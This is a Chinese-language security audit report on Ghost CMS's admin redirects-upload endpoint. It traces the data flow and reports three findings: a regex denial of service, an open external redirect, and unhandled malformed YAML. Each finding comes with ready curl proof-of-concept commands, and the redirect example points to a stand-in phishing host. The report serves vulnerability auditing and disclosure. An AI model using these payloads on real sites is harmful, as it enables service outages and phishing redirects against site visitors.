# 接口审计报告

## 1. 审计入口
- 审计函数：`api.redirects.upload`
- 路由/URL：`POST /ghost/api/admin/redirects/upload`
- 文件位置：
  - [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):332
  - [ghost/core/core/server/api/endpoints/redirects.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/redirects.js):37
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 文件上传 | `redirects` | multipart/form-data | `.json` 或 `.yaml` | 是 | 路由使用 `upload.validation({type:'redirects'})` |
| 文件名 | `frame.file.originalname` | 上传文件元数据 | string | 是 | 决定 `ext` |
| 文件内容 | `frame.file.path` | 临时文件 | 文本 | 是 | 进入 JSON/YAML 解析器 |
| 认证上下文 | session / admin token | `mw.authAdminApi` | cookie / Authorization | 是 | integration token 不在 redirects allowlist 中 |

## 3. 数据流分析

1. 路由位于 [ghost/core/core/server/web/api/endpoints/admin/routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):332，链路为：
   - `mw.authAdminApi`
   - `apiMw.upload.single('redirects')`
   - `apiMw.upload.validation({type: 'redirects'})`
   - `http(api.redirects.upload)`
2. `upload.validation({type:'redirects'})` 仅校验 MIME 与扩展名，允许 `.json` 与 `.yaml`。
3. 控制器 [ghost/core/core/server/api/endpoints/redirects.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/redirects.js):37 直接调用 `customRedirects.api.setFromFilePath(frame.file.path, frame.file.ext)`。
4. 在 [ghost/core/core/server/services/custom-redirects/custom-redirects-api.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/custom-redirects/custom-redirects-api.js) 中：
   - 读取上传文件
   - JSON 使用 `JSON.parse`，YAML 使用 `yaml.load`
   - 转换为 `{from,to,permanent}` 数组
   - 调用 `validate(parsed)`
   - 将现有 redirects 备份后替换为新文件
   - 对每一条 redirect 调 `redirectManager.addRedirect()`
5. `validate()` 位于 [ghost/core/core/server/services/custom-redirects/validation.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/custom-redirects/validation.js)：
   - 仅检查是否为数组、`from/to` 是否存在
   - 对 `from` 只做一次 `new RegExp(redirect.from)` 可编译性检查
6. 动态重定向运行时位于 [ghost/core/core/server/services/lib/dynamic-redirect-manager.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/lib/dynamic-redirect-manager.js)：
   - `buildRegex()` 把 `from` 变成真正用于匹配请求路径的 RegExp
   - `setupRedirect()` 在每个前台请求上执行 `currentURL.pathname.replace(fromRegex, toURL.pathname)`

## 4. 漏洞列表

### 漏洞 1: 可上传灾难性回溯正则，导致前台请求级 ReDoS
- 结论：存在
- 漏洞等级：高
- 漏洞原理：
  `validate()` 只验证 `redirect.from` 是否能成功编译为 RegExp，并不限制其复杂度。攻击者可上传诸如 `^(a+)+$`、`(.*a){20}` 一类的高复杂度模式。上传后该 regex 会被安装进 `DynamicRedirectManager`，并在每次前台请求时执行匹配/replace，形成持续性的请求级 ReDoS。
- 漏洞触发数据流：
  `POST /redirects/upload` -> `parseRedirectsFile()` -> `validate()` 仅 `new RegExp()` 检查 -> `redirectManager.addRedirect()` -> `buildRegex()` -> 前台请求进入 `router.get(fromRegex)`/`pathname.replace(fromRegex, ...)` -> 正则灾难性回溯。
- 漏洞触发 URL 参数构造：
  ```yaml
  302:
    "^(a+)+$": "/target/"
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat >/tmp/redirects.yaml <<'EOF'
  302:
    "^(a+)+$": "/target/"
  EOF

  curl -s -X POST 'https://target/ghost/api/admin/redirects/upload' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'redirects=@/tmp/redirects.yaml;type=application/yaml'

  curl 'https://target/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!'
  ```
- 影响：
  可把一次后台配置上传变成持续影响前台请求的拒绝服务配置。
- 利用前提：
  需要后台会话或 staff token。
- 现有防护：
  只校验 regex 语法合法，不校验复杂度。
- 绕过/失败原因分析：
  不需要绕过，问题来自运行时直接执行管理员提供的正则。

### 漏洞 2: 重定向目标 `to` 缺少安全约束，可被配置为外部跳转用于钓鱼或品牌滥用
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  `to` 字段会被 `parseURL()` 解析，若存在 hostname 则不会加站点子目录，最终直接 `res.redirect()` 到外部地址。虽然这可能是功能设计的一部分，但从安全视角看，接口允许后台凭据持有者把站点任意路径变成外部跳转器。
- 漏洞触发数据流：
  上传 redirects 文件 -> `parseRedirectsFile()` -> `redirectManager.addRedirect(from,to)` -> 前台命中 `fromRegex` -> `res.redirect(301/302, externalURL)`
- 漏洞触发 URL 参数构造：
  ```json
  [
    {"from": "^/promo/?$", "to": "https://evil.example/phish", "permanent": false}
  ]
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat >/tmp/redirects.json <<'EOF'
  [{"from":"^/promo/?$","to":"https://evil.example/phish","permanent":false}]
  EOF

  curl -s -X POST 'https://target/ghost/api/admin/redirects/upload' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'redirects=@/tmp/redirects.json;type=application/json'
  ```
- 影响：
  可把受信任站点域名变成跳板，辅助钓鱼、恶意分流和品牌滥用。
- 利用前提：
  需要后台权限。
- 现有防护：
  无站内/站外目标限制。
- 绕过/失败原因分析：
  这是功能性风险，不依赖代码绕过。

### 漏洞 3: YAML 结构缺少健壮性校验，异常输入可能触发未处理错误路径
- 结论：待验证
- 漏洞等级：低
- 漏洞原理：
  `parseRedirectsFile()` 假定 `configYaml['301']` 和 `configYaml['302']` 可被 `for...in` 遍历，但没有显式保证它们是对象。某些边界 YAML 结构可能导致 `TypeError` 并沿调用栈返回 500，而不是受控的 `ValidationError`。
- 漏洞触发数据流：
  异常 YAML -> `yaml.load()` -> `configYaml['302']`/`configYaml['301']` 不是对象 -> `for...in` 遍历异常 -> `setFromFilePath()` 失败。
- 漏洞触发 URL 参数构造：
  ```yaml
  302: 1
  301: null
  ```
- 漏洞利用脚本或命令行：
  ```bash
  cat >/tmp/bad-redirects.yaml <<'EOF'
  302: 1
  301: null
  EOF

  curl -i -X POST 'https://target/ghost/api/admin/redirects/upload' \
    -H 'Authorization: Ghost STAFF_TOKEN' \
    -F 'redirects=@/tmp/bad-redirects.yaml;type=application/yaml'
  ```
- 影响：
  更偏错误处理与健壮性问题，可能导致后台报错而不是稳定拒绝。
- 利用前提：
  需要后台权限。
- 现有防护：
  只有顶层对象检查。
- 绕过/失败原因分析：
  需要实际运行验证该异常是否被框架捕获为 4xx 还是 5xx。

## 5. 待验证点
- 需要实测灾难性回溯 regex 在真实流量路径上的 CPU 影响。
- 需要确认业务是否真的需要支持任意外部 `to` 跳转。
- 需要验证异常 YAML 结构是否会落为 500。

## 6. 结论
`POST /ghost/api/admin/redirects/upload` 的最高风险点是把管理员上传的正则直接装入前台请求匹配链路。由于当前只检查“能否编译”，不检查复杂度，这个接口天然带有配置型 ReDoS 能力，优先级应较高。
